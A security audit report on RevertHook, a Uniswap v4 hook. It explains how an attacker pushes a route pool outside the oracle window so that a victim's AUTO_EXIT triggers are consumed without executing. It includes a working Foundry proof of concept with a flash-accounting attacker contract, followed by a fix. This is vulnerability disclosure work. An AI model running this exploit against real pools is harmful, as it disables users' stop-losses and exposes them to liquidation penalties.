# Route pool price check runs after trigger removal, so a flash-pushed route pool silently disables swap-based hook automation

## Summary
RevertHook only starts a trigger-driven action while the position pool's price is inside the oracle window. When the position pool is outside the window, `_afterSwap` dispatches nothing and the triggers stay armed for a later swap. When a hook owner configures an external swap route for a pair, as the Base deployment does for ETH/USDC and WETH/USDC, the hook's swaps run in that route pool instead, and the route pool's price is checked against the same window only inside the action, after `_handleAutoExit` / `_handleAutoRange` have already removed every trigger of the position. If the route pool is outside the window at that moment, the action reverts, the failure is swallowed, and the triggers are gone for good while the position's config still shows the automation as active. Anyone can create that state on purpose: inside a single PoolManager unlock, an attacker pushes the route pool out of the window, pushes the position pool across a victim's trigger, and pushes both pools back. Flash accounting means the attacker needs no capital and pays only swap fees and price impact. This hits every trigger-driven action that swaps: AUTO_EXIT and AUTO_RANGE lose all of the position's triggers, and AUTO_LEVERAGE loses the fired one. The worst case is a vault borrower's AUTO_EXIT stop-loss, which is disabled without any on-chain sign, so the position is later liquidated with a penalty, for which the attacker can be the liquidator.

## Finding Description
RevertHook executes automation from `afterSwap`. Before it touches any trigger, `_afterSwap` reads the oracle and stops if the position pool's live tick is outside `oracleTick ± _maxTicksFromOracle`. Only after these checks does it pop the triggers at the crossed tick:

`RevertHookCallbacks.sol::_afterSwap` L120-L124, L145-L147, L161-L162: https://cantina.xyz/code/e275368c-547d-4d91-a418-053ad31082a8/src/hook/RevertHookCallbacks.sol?lines=120,162
```solidity
(bool oracleOk, int24 lowerOracleBound, int24 upperOracleBound) =
    _tryOracleTickBounds(key.currency0, key.currency1);
if (!oracleOk) {
    return (this.afterSwap.selector, 0);
}
...
    if (_outsideOracleWindow(poolId, lowerOracleBound, upperOracleBound)) {
        break;
    }
...
    (uint256[] memory tokenIdsAtTick, bool tickDrained) =
        list.popTokenIds(tick, _MAX_EXECUTIONS_PER_SWAP - executedActions);
```

This ordering is the stated safety model for hook swaps, which have no `amountOutMin`. The accepted risk `AUDIT-ACCEPTED-HOOK-SWAP-NO-SLIPPAGE-FLOOR` relies on it and states that a price outside the window leaves the triggers armed:

`RevertHookSwapActions.sol::executeSwap` L140-L145, L152: https://cantina.xyz/code/e275368c-547d-4d91-a418-053ad31082a8/src/hook/RevertHookSwapActions.sol?lines=140,152
```solidity
//   - trigger-driven actions (AUTO_RANGE / AUTO_EXIT / AUTO_LEVERAGE / AUTO_LEND) run
//     only from _afterSwap, which dispatches nothing while the live tick is outside
//     [oracleTick - _maxTicksFromOracle, oracleTick + _maxTicksFromOracle], re-checks
//     after every executed action and requeues the rest of a tick when an action's own
//     swap leaves the window; a swap that overshoots leaves the triggers armed for a
//     later swap that ends inside it, ...
...
//   - a configured external route is price-checked immediately before its swap.
```

The last line is where the two paths diverge. With a route configured in `HookRouteController`, `_resolveSwapPool` returns the route pool for the action's swaps, and `_executeSwapResolved` checks that pool against the oracle right before swapping. That check runs deep inside the action. By then `_handleAutoExit` has already removed all of the position's triggers, which the `AUDIT-ACCEPTED-HOOK-TRIGGER-CONSUME` comment describes as consuming them before execution:

`RevertHookExecution.sol::_handleAutoExit` L96-L107: https://cantina.xyz/code/e275368c-547d-4d91-a418-053ad31082a8/src/hook/RevertHookExecution.sol?lines=96,107
```solidity
// @custom:accepted-risk AUDIT-ACCEPTED-HOOK-TRIGGER-CONSUME
// Triggers are consumed before action execution. Failed actions emit recovery
// events rather than automatically re-arming the fired trigger.
_removePositionTriggersWithConfig(tokenId, poolKey, _positionConfigs[tokenId]);

if (!_executePositionAction(
        owner,
        tokenId,
        abi.encodeCall(this.autoExit, (poolKey, tokenId, isUpperTrigger)),
        abi.encodeCall(positionActions.autoExit, (poolKey, tokenId, isUpperTrigger))
    )) {
    _emitActionFailed(tokenId, Mode.AUTO_EXIT);
}
```

`RevertHookActionBase.sol::_executeSwapResolved` L251: https://cantina.xyz/code/e275368c-547d-4d91-a418-053ad31082a8/src/hook/RevertHookActionBase.sol?lines=251,251
```solidity
if (validateOracle || mode == Mode.AUTO_COLLECT) _validateSwapPoolPrice(swapPool);
```

`RevertHookActionBase.sol::_validateSwapPoolPrice` L278-L280: https://cantina.xyz/code/e275368c-547d-4d91-a418-053ad31082a8/src/hook/RevertHookActionBase.sol?lines=278,280
```solidity
if (_maxTicksFromOracle < 0 || tickDifference > int256(_maxTicksFromOracle)) {
    revert SwapPoolPriceOutOfBounds(swapTick, oracleTick);
}
```

The revert unwinds the whole action. For a vault position the hook runs it through `vault.transform`, and `_transformViaVault` catches the failure and returns `false`. For a wallet position the delegatecall returns `false`. In both cases `_handleAutoExit` only emits `HookActionFailed`. `_removePositionTriggersWithConfig` removes all of the position's trigger ticks, in both directions and for every mode, so nothing is left to fire later. The config is not touched, because the action that would have deactivated it was rolled back, so `positionConfigs` still shows AUTO_EXIT. `_handleAutoRange` follows the same order and fails the same way.

The same condition, a pool price more than `_maxTicksFromOracle` away from the oracle, therefore has opposite results depending on which pool it applies to. If it is the position pool, the hook does nothing and keeps the triggers for a later swap, which is the documented design. If it is the route pool, the hook removes the triggers first and then fails, so the automation is lost. Every AUTO_EXIT of a vault position with debt swaps through the route, because the exit converts the other token into the vault asset to repay the loan (`_autoExitWithDebtRepayment` → `_swapToLendToken` → `_executeSwap`). The same applies to an AUTO_EXIT that swaps on exit, to AUTO_RANGE, whose rebalancing swap goes through `_calculateAndSwap` → `_executeSwapResolved` with the route, and to AUTO_LEVERAGE, which swaps through the same helpers. `_handleAutoLeverage` does not call `_removePositionTriggersWithConfig`, but the fired trigger was already popped by `_afterSwap`, so the failed leverage step is lost as well; it only sets `autoLeverageNeedsAttention` and waits for the owner to reconfigure the position.

Anyone can make the route pool fail exactly when a victim's trigger fires. The route pool is an ordinary hookless pool that anyone can trade in, and the oracle price cannot move inside a transaction. An attacker opens one PoolManager unlock from their own contract. In it, they swap the route pool past `_maxTicksFromOracle` from the oracle price. They then swap the position pool across the victim's trigger while staying inside the window, so `_afterSwap` dispatches the victim's AUTO_EXIT, removes its triggers, and the exit fails on the route check. Finally they swap both pools back and settle. v4 flash accounting only requires the attacker's deltas to be zero when the unlock ends, so the swaps need no capital, and the attacker pays only the net amount: the swap fees of the two round trips plus a small price impact. Every position whose trigger lies on the crossed ticks fails in the same swap, up to `_MAX_EXECUTIONS_PER_SWAP` actions.

The same loss also happens without an attacker. When the market moves fast, a thinner or slower route pool can drift more than `_maxTicksFromOracle` away from the oracle while the position pool is still inside the window. Any ordinary swap that crosses a trigger in that state fails the action and consumes its triggers.

## Impact Explanation
Medium. Every trigger-driven action that swaps through the route can be made to fail, and the failure is not retried. After the attack the position keeps its liquidity and its debt, and only a `HookActionFailed` event records what happened. The loss of automation depends on the mode.

For AUTO_EXIT and AUTO_RANGE, `_removePositionTriggersWithConfig` has removed all of the position's trigger ticks, in both directions, while the config still shows the mode as active. Later price moves never fire the automation again until the owner notices and calls `setPositionConfig` again, and an owner who believes the automation is armed has no reason to watch the position. For a vault position with debt, AUTO_EXIT is the stop-loss that closes the position and repays the loan before it becomes liquidatable. Without it, a continued move against the position makes the loan unhealthy, and the position is liquidated with a penalty of 2% to 10% of the debt (`MIN_LIQUIDATION_PENALTY_X32` to `MAX_LIQUIDATION_PENALTY_X32`) that a working stop-loss would have avoided. The attacker can disable the stop-loss and later be the liquidator who collects that penalty. For AUTO_RANGE, the position stays in a range the price has left and earns no LP fees. Because both positions are still recorded as automated, their activation clock keeps running, and the hook keeps charging its protocol fee on their LP fees for automation that no longer exists.

For AUTO_LEVERAGE, the trigger that fired is consumed and the loan is not moved back toward its target leverage at that price. The other direction's trigger stays armed and the hook sets `autoLeverageNeedsAttention`, so this mode loses one rebalancing step rather than all of its automation, and the owner can see that a step failed.

This goes beyond `AUDIT-ACCEPTED-HOOK-TRIGGER-CONSUME`. That entry accepts that an action which fails is not re-armed. It does not accept that a third party can make a victim's action fail at will, at the cost of swap fees. It also does not cover a price condition that the hook's own design handles by keeping the triggers: for the position pool, a price outside the oracle window leaves the triggers armed, as the `AUDIT-ACCEPTED-HOOK-SWAP-NO-SLIPPAGE-FLOOR` entry states. The route pool check enforces the same window, but only after the triggers have already been removed.

## Likelihood Explanation
Medium. Routes are part of the deployment: the Base script configures hookless routes for ETH/USDC and WETH/USDC in both directions, so every RevertHook position of those pairs swaps through the route pool. The attack only needs the victim's trigger to lie within `_maxTicksFromOracle` of the oracle price, so that the position pool can be moved across it while staying inside the window. With the deployed window of 100 ticks this means about 1% from the price, which is exactly when a stop-loss is about to matter.

The attack needs no capital and no special role. With flash accounting, the attacker's cost is the fees of two round trips, the LP fee (and any v4 protocol fee) of each pool on the volume needed to move that pool out and back, plus price impact. That is small next to the value of a vault position's stop-loss and the liquidation penalty that follows. It does not rely on transaction ordering against the victim: the attacker runs the whole sequence in their own transaction, at a time of their choosing. The same failure also occurs without an attacker whenever the route pool drifts outside the window in a fast market.

## Proof of Concept
The setup creates a RevertHook position pool and a hookless route pool for the same pair, configures the route in `HookRouteController` as the Base deployment does, and points the oracle at a separate pool that nobody trades, so the oracle price stays fixed. A victim holds a vault position with debt and AUTO_EXIT one tick spacing below the price. An attacker contract holds only a small budget for fees.

The first test starts with a normal fall of the position pool across the victim's trigger, inside the oracle window, and checks that AUTO_EXIT repays the debt and closes the position. From the same starting state, the attacker contract then runs the attack inside one PoolManager unlock: it pushes the route pool just outside the window, pushes the position pool across the trigger as in the normal case, pushes both pools back and settles. The test checks that the attacker sold far more tokens than it holds, that `HookActionFailed` was emitted for the victim's AUTO_EXIT, that the debt and the liquidity are unchanged, that the position's triggers are gone while its config still shows AUTO_EXIT, and that a later ordinary fall across the trigger no longer closes the position.

The second test moves the position pool itself past the trigger and outside the oracle window in one swap, and checks that the hook executes nothing and keeps the trigger armed.

Create a new file `test/POC_RoutePoolCheckConsumesAutoExit.t.sol` and paste the code below into it:

```solidity
// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.30;

import {Vm} from "forge-std/Vm.sol";
import {IERC20} from "@openzeppelin/contracts/token/ERC20/IERC20.sol";
import {IERC721} from "@openzeppelin/contracts/token/ERC721/IERC721.sol";
import {IHooks} from "@uniswap/v4-core/src/interfaces/IHooks.sol";
import {IPoolManager} from "@uniswap/v4-core/src/interfaces/IPoolManager.sol";
import {IUnlockCallback} from "@uniswap/v4-core/src/interfaces/callback/IUnlockCallback.sol";
import {SwapParams} from "@uniswap/v4-core/src/types/PoolOperation.sol";
import {BalanceDelta} from "@uniswap/v4-core/src/types/BalanceDelta.sol";
import {TransientStateLibrary} from "@uniswap/v4-core/src/libraries/TransientStateLibrary.sol";
import {Hooks} from "@uniswap/v4-core/src/libraries/Hooks.sol";
import {PoolKey} from "@uniswap/v4-core/src/types/PoolKey.sol";
import {PoolId, PoolIdLibrary} from "@uniswap/v4-core/src/types/PoolId.sol";
import {Currency} from "@uniswap/v4-core/src/types/Currency.sol";
import {TickMath} from "@uniswap/v4-core/src/libraries/TickMath.sol";
import {StateLibrary} from "@uniswap/v4-core/src/libraries/StateLibrary.sol";
import {Constants} from "@uniswap/v4-core/test/utils/Constants.sol";
import {Actions} from "@uniswap/v4-periphery/src/libraries/Actions.sol";
import {IWETH9} from "@uniswap/v4-periphery/src/interfaces/external/IWETH9.sol";

import {RevertHook} from "src/RevertHook.sol";
import {RevertHookState} from "src/hook/RevertHookState.sol";
import {HookRouteController} from "src/hook/HookRouteController.sol";
import {PositionModeFlags} from "src/hook/lib/PositionModeFlags.sol";
import {V4Vault} from "src/vault/V4Vault.sol";
import {InterestRateModel} from "src/vault/InterestRateModel.sol";

import {BaseTest} from "./utils/BaseTest.sol";
import {MockV4Oracle} from "./utils/MockV4Oracle.sol";

contract POC_RoutePoolCheckConsumesAutoExit is BaseTest {
    using PoolIdLibrary for PoolKey;

    // liquidity of the other LPs in the position pool and in the route pool
    uint128 constant POOL_LIQUIDITY = 100e18;
    // liquidity of the victim's position
    uint128 constant VICTIM_LIQUIDITY = 10e18;
    // currency1 the victim borrows against the position
    uint256 constant VICTIM_DEBT = 0.02 ether;
    // amount sold by each small swap that moves a pool
    uint256 constant SWAP_STEP = 1e16;
    // single swap that jumps the position pool past the oracle window at once
    uint256 constant JUMP_SWAP = 1e18;
    // the only tokens the attacker holds, to pay swap fees and price impact at settlement
    uint256 constant ATTACKER_BUDGET = 0.01 ether;

    Currency currency0;
    Currency currency1;
    PoolKey positionPool; // RevertHook pool holding the victim's position
    PoolKey routePool; // hookless pool configured as the hook's external swap route
    RevertHook hook;
    MockV4Oracle v4Oracle;
    V4Vault vault;

    address victim = makeAddr("victim");
    address trader = makeAddr("trader");
    FlashAttacker attacker;
    uint256 victimId;

    function setUp() public {
        // deploy PoolManager, PositionManager, routers, two tokens, the mock oracle and RevertHook
        deployArtifactsAndLabel();
        (currency0, currency1) = deployCurrencyPair();
        v4Oracle = new MockV4Oracle(positionManager);
        HookRouteController routeController = _deployRevertHook();

        // position pool with RevertHook and a hookless route pool, both at price 1 (tick 0)
        positionPool = PoolKey(currency0, currency1, 3000, 60, IHooks(address(hook)));
        routePool = PoolKey(currency0, currency1, 500, 10, IHooks(address(0)));
        poolManager.initialize(positionPool, Constants.SQRT_PRICE_1_1);
        poolManager.initialize(routePool, Constants.SQRT_PRICE_1_1);
        _mintFullRange(positionPool, POOL_LIQUIDITY, address(this));
        _mintFullRange(routePool, POOL_LIQUIDITY, address(this));

        // the oracle reads an untouched pool at tick 0, so its price cannot move inside a transaction
        PoolKey memory oraclePool = PoolKey(currency0, currency1, 10000, 200, IHooks(address(0)));
        poolManager.initialize(oraclePool, Constants.SQRT_PRICE_1_1);
        v4Oracle.setPoolKey(Currency.unwrap(currency0), Currency.unwrap(currency1), oraclePool);

        // hook swaps of this pair go through the route pool, as in the deployment scripts
        routeController.setRoute(Currency.unwrap(currency0), Currency.unwrap(currency1), 500, 10, IHooks(address(0)));
        routeController.setRoute(Currency.unwrap(currency1), Currency.unwrap(currency0), 500, 10, IHooks(address(0)));

        // deploy the vault lending currency1, allow the hook and set it as transformer
        vault = new V4Vault(
            "Revert Lend", "rL", Currency.unwrap(currency1), positionManager, new InterestRateModel(0, 0, 0, 0), v4Oracle, IWETH9(address(0))
        );
        uint32 collateralFactor = uint32((uint256(1) << 32) * 9 / 10);
        vault.setTokenConfig(Currency.unwrap(currency0), collateralFactor, type(uint32).max);
        vault.setTokenConfig(Currency.unwrap(currency1), collateralFactor, type(uint32).max);
        vault.setLimits(0, 100 ether, 100 ether, 100 ether, 100 ether);
        vault.setHookAllowList(address(hook), true);
        vault.setTransformer(address(hook), true);
        hook.setVault(address(vault));
        IERC20(Currency.unwrap(currency1)).approve(address(vault), 10 ether);
        vault.deposit(10 ether, address(this));

        // victim puts a position in the vault, borrows and sets AUTO_EXIT one spacing below the price
        victimId = _mint(positionPool, -60, 60, VICTIM_LIQUIDITY, victim);
        vm.startPrank(victim);
        IERC721(address(positionManager)).approve(address(vault), victimId);
        vault.create(victimId, victim);
        vault.approveTransform(victimId, address(hook), true);
        vault.borrow(victimId, VICTIM_DEBT);
        hook.setPositionConfig(victimId, _autoExitConfig(-60));
        vm.stopPrank();

        // fund an ordinary trader who moves the market
        deal(Currency.unwrap(currency0), trader, 100 ether);
        deal(Currency.unwrap(currency1), trader, 100 ether);
        vm.startPrank(trader);
        IERC20(Currency.unwrap(currency0)).approve(address(swapRouter), type(uint256).max);
        IERC20(Currency.unwrap(currency1)).approve(address(swapRouter), type(uint256).max);
        vm.stopPrank();

        // deploy the attacker contract holding only a small budget for fees
        attacker = new FlashAttacker(poolManager, positionPool, routePool);
        deal(Currency.unwrap(currency0), address(attacker), ATTACKER_BUDGET);
        deal(Currency.unwrap(currency1), address(attacker), ATTACKER_BUDGET);
    }

    function test_routePoolOutsideWindow_consumesAutoExit() public {
        uint256 snapshot = vm.snapshotState();

        // normal case: the position pool falls across the trigger inside the oracle window, AUTO_EXIT repays the loan
        _sellUntilTickBelow(positionPool, -60);
        assertGe(_tick(positionPool), -100, "position pool stays inside the oracle window");
        assertEq(vault.loans(victimId), 0, "normal case: AUTO_EXIT repaid the debt");
        assertEq(positionManager.getPositionLiquidity(victimId), 0, "normal case: position closed");

        vm.revertToState(snapshot);

        // attacker runs the whole attack inside one PoolManager unlock with flash accounting:
        // route pool out of the window, position pool across the trigger, both pools back, then settles
        vm.recordLogs();
        attacker.attack();
        Vm.Log[] memory logs = vm.getRecordedLogs();
        // the attacker moved far more tokens than it holds
        assertGt(attacker.grossInput0(), ATTACKER_BUDGET, "flash volume in currency0 above the budget");
        assertGt(attacker.grossInput1(), ATTACKER_BUDGET, "flash volume in currency1 above the budget");

        // AUTO_EXIT failed on the route price check: loan and liquidity untouched
        assertTrue(_autoExitFailedEmitted(logs), "AUTO_EXIT failed");
        assertEq(vault.loans(victimId), VICTIM_DEBT, "debt unchanged");
        assertEq(positionManager.getPositionLiquidity(victimId), VICTIM_LIQUIDITY, "liquidity unchanged");
        // the trigger is consumed while the config still shows AUTO_EXIT
        assertEq(_triggerTickCount(), 0, "trigger consumed");
        (uint8 modeFlags,,,,,,,,,,,,) = hook.positionConfigs(victimId);
        assertEq(modeFlags, PositionModeFlags.MODE_AUTO_EXIT, "config still AUTO_EXIT");

        // a later normal fall across the trigger, with the route pool back in the window, no longer exits
        _sellUntilTickBelow(positionPool, -60);
        assertEq(vault.loans(victimId), VICTIM_DEBT, "stop-loss is dead: debt still open");
        assertEq(positionManager.getPositionLiquidity(victimId), VICTIM_LIQUIDITY, "stop-loss is dead: position open");
    }

    function test_positionPoolOutsideWindow_keepsTrigger() public {
        // the position pool jumps past the trigger and outside the oracle window in one swap
        vm.prank(trader);
        _swap(positionPool, true, JUMP_SWAP);
        assertLt(_tick(positionPool), -100, "position pool outside the oracle window");

        // the hook dispatches nothing and keeps the trigger armed
        assertEq(vault.loans(victimId), VICTIM_DEBT, "debt unchanged");
        assertGt(_triggerTickCount(), 0, "trigger kept");
    }

    ////////////////////////////////////////////////////////////////////////////////////////////////////
    ////// helper function //////
    ////////////////////////////////////////////////////////////////////////////////////////////////////

    // deploy the full RevertHook stack at an address carrying the hook's permission flags
    function _deployRevertHook() internal returns (HookRouteController routeController) {
        address flags = address(
            uint160(
                Hooks.AFTER_INITIALIZE_FLAG | Hooks.BEFORE_SWAP_FLAG | Hooks.AFTER_SWAP_FLAG
                    | Hooks.BEFORE_ADD_LIQUIDITY_FLAG | Hooks.AFTER_ADD_LIQUIDITY_FLAG
                    | Hooks.BEFORE_REMOVE_LIQUIDITY_FLAG | Hooks.AFTER_REMOVE_LIQUIDITY_FLAG
                    | Hooks.AFTER_ADD_LIQUIDITY_RETURNS_DELTA_FLAG | Hooks.AFTER_REMOVE_LIQUIDITY_RETURNS_DELTA_FLAG
            ) ^ (0x4444 << 144)
        );
        RevertHookStack memory stack = deployRevertHookStack(flags, v4Oracle, makeAddr("protocolFeeRecipient"));
        hook = stack.hook;
        routeController = stack.routeController;
    }

    // mint a new LP NFT to owner holding `liquidity` in [lower, upper] of `key`, paid by this test contract
    function _mint(PoolKey memory key, int24 lower, int24 upper, uint128 liquidity, address owner)
        internal
        returns (uint256 id)
    {
        bytes memory actions = abi.encodePacked(uint8(Actions.MINT_POSITION), uint8(Actions.SETTLE_PAIR));
        bytes[] memory params = new bytes[](2);
        params[0] =
            abi.encode(key, lower, upper, liquidity, type(uint128).max, type(uint128).max, owner, Constants.ZERO_BYTES);
        params[1] = abi.encode(key.currency0, key.currency1);
        positionManager.modifyLiquidities(abi.encode(actions, params), block.timestamp);
        id = positionManager.nextTokenId() - 1;
    }

    function _mintFullRange(PoolKey memory key, uint128 liquidity, address owner) internal {
        _mint(key, TickMath.minUsableTick(key.tickSpacing), TickMath.maxUsableTick(key.tickSpacing), liquidity, owner);
    }

    // config: AUTO_EXIT with a swap when the price falls to exitTickLower, no upper exit
    function _autoExitConfig(int24 exitTickLower) internal pure returns (RevertHookState.PositionConfig memory config) {
        config.modeFlags = PositionModeFlags.MODE_AUTO_EXIT;
        config.autoExitTickLower = exitTickLower;
        config.autoExitTickUpper = type(int24).max;
        config.autoExitSwapOnLowerTrigger = true;
        config.autoExitSwapOnUpperTrigger = true;
        config.autoRangeLowerLimit = type(int24).min;
        config.autoRangeUpperLimit = type(int24).max;
    }

    // trader sells currency0 on `key` in small steps until its tick is below `targetTick`
    function _sellUntilTickBelow(PoolKey memory key, int24 targetTick) internal {
        while (_tick(key) >= targetTick) {
            vm.prank(trader);
            _swap(key, true, SWAP_STEP);
        }
    }

    function _swap(PoolKey memory key, bool zeroForOne, uint256 amountIn) internal {
        swapRouter.swapExactTokensForTokens({
            amountIn: amountIn,
            amountOutMin: 0,
            zeroForOne: zeroForOne,
            poolKey: key,
            hookData: Constants.ZERO_BYTES,
            receiver: trader,
            deadline: block.timestamp
        });
    }

    function _tick(PoolKey memory key) internal view returns (int24 tick) {
        (, tick,,) = StateLibrary.getSlot0(poolManager, key.toId());
    }

    // number of distinct trigger ticks registered in the position pool
    function _triggerTickCount() internal view returns (uint32) {
        (, uint32 lowerCount,) = hook.lowerTriggerAfterSwap(positionPool.toId());
        (, uint32 upperCount,) = hook.upperTriggerAfterSwap(positionPool.toId());
        return lowerCount + upperCount;
    }

    // true if the logs hold HookActionFailed(victimId, AUTO_EXIT) emitted by the hook
    function _autoExitFailedEmitted(Vm.Log[] memory logs) internal view returns (bool) {
        bytes32 topic = keccak256("HookActionFailed(uint256,uint8)");
        for (uint256 i; i < logs.length; ++i) {
            if (
                logs[i].emitter == address(hook) && logs[i].topics.length > 1 && logs[i].topics[0] == topic
                    && uint256(logs[i].topics[1]) == victimId
                    && abi.decode(logs[i].data, (uint8)) == uint8(RevertHookState.Mode.AUTO_EXIT)
            ) {
                return true;
            }
        }
        return false;
    }
}

// attacker contract: runs the attack inside one PoolManager unlock and only pays the net balance at the end
contract FlashAttacker is IUnlockCallback {
    using TransientStateLibrary for IPoolManager;

    IPoolManager immutable poolManager;
    PoolKey positionPool;
    PoolKey routePool;

    uint256 public grossInput0; // currency0 sold across all swaps
    uint256 public grossInput1; // currency1 sold across all swaps

    constructor(IPoolManager _poolManager, PoolKey memory _positionPool, PoolKey memory _routePool) {
        poolManager = _poolManager;
        positionPool = _positionPool;
        routePool = _routePool;
    }

    function attack() external {
        poolManager.unlock("");
    }

    function unlockCallback(bytes calldata) external returns (bytes memory) {
        // push the route pool just outside the oracle window (oracle tick 0, window 100 ticks)
        _swapTo(routePool, false, 101);
        // push the position pool across the victim's trigger at -60, staying inside the window
        _swapTo(positionPool, true, -70);
        // push both pools back to tick 0
        _swapTo(positionPool, false, 0);
        _swapTo(routePool, true, 0);
        // pay what is owed and take what is due
        _settle(positionPool.currency0);
        _settle(positionPool.currency1);
        return "";
    }

    // exact-input swap with an unlimited amount, stopped by the price limit at `targetTick`
    function _swapTo(PoolKey memory key, bool zeroForOne, int24 targetTick) internal {
        BalanceDelta delta = poolManager.swap(
            key, SwapParams(zeroForOne, -int256(1e30), TickMath.getSqrtPriceAtTick(targetTick)), ""
        );
        if (zeroForOne) grossInput0 += uint256(int256(-delta.amount0()));
        else grossInput1 += uint256(int256(-delta.amount1()));
    }

    function _settle(Currency currency) internal {
        int256 delta = poolManager.currencyDelta(address(this), currency);
        if (delta < 0) {
            poolManager.sync(currency);
            IERC20(Currency.unwrap(currency)).transfer(address(poolManager), uint256(-delta));
            poolManager.settle();
        } else if (delta > 0) {
            poolManager.take(currency, address(this), uint256(delta));
        }
    }
}
```

## Recommendation
Check the route pools under the same rule as the position pool, before any trigger is popped, so that a route outside the oracle window defers the walk instead of consuming the triggers. The main hook needs read access to `HookRouteController` for this (for example as an immutable, as the action sidecars already have):

```diff
         (bool oracleOk, int24 lowerOracleBound, int24 upperOracleBound) =
             _tryOracleTickBounds(key.currency0, key.currency1);
-        if (!oracleOk) {
+        if (!oracleOk || !_routesInsideOracleWindow(key, lowerOracleBound, upperOracleBound)) {
             return (this.afterSwap.selector, 0);
         }
```

```diff
+    /// @dev A configured external route must satisfy the same oracle window as the position pool
+    ///      before any trigger is consumed, otherwise its swap fails after the triggers are removed.
+    function _routesInsideOracleWindow(PoolKey calldata key, int24 lowerBound, int24 upperBound)
+        internal
+        view
+        returns (bool)
+    {
+        return _routeInsideWindow(key, key.currency0, key.currency1, lowerBound, upperBound)
+            && _routeInsideWindow(key, key.currency1, key.currency0, lowerBound, upperBound);
+    }
+
+    function _routeInsideWindow(
+        PoolKey calldata key,
+        Currency tokenIn,
+        Currency tokenOut,
+        int24 lowerBound,
+        int24 upperBound
+    ) internal view returns (bool) {
+        (bool hasRoute, uint24 fee, int24 tickSpacing, IHooks hooks) =
+            hookRouteController.route(Currency.unwrap(tokenIn), Currency.unwrap(tokenOut));
+        if (!hasRoute) return true;
+        PoolKey memory route = PoolKey(key.currency0, key.currency1, fee, tickSpacing, hooks);
+        if (PoolId.unwrap(route.toId()) == PoolId.unwrap(key.toId())) return true;
+        return !_outsideOracleWindow(route.toId(), lowerBound, upperBound);
+    }
```

The route should also be re-checked after every executed action, in the same place where `_afterSwap` re-checks the position pool, because an earlier action's own swap moves the route pool. Alternatively, the action can return a distinct "deferred" result when `_validateSwapPoolPrice` fails, and `_handleAutoExit` / `_handleAutoRange` can then re-add the triggers they removed.
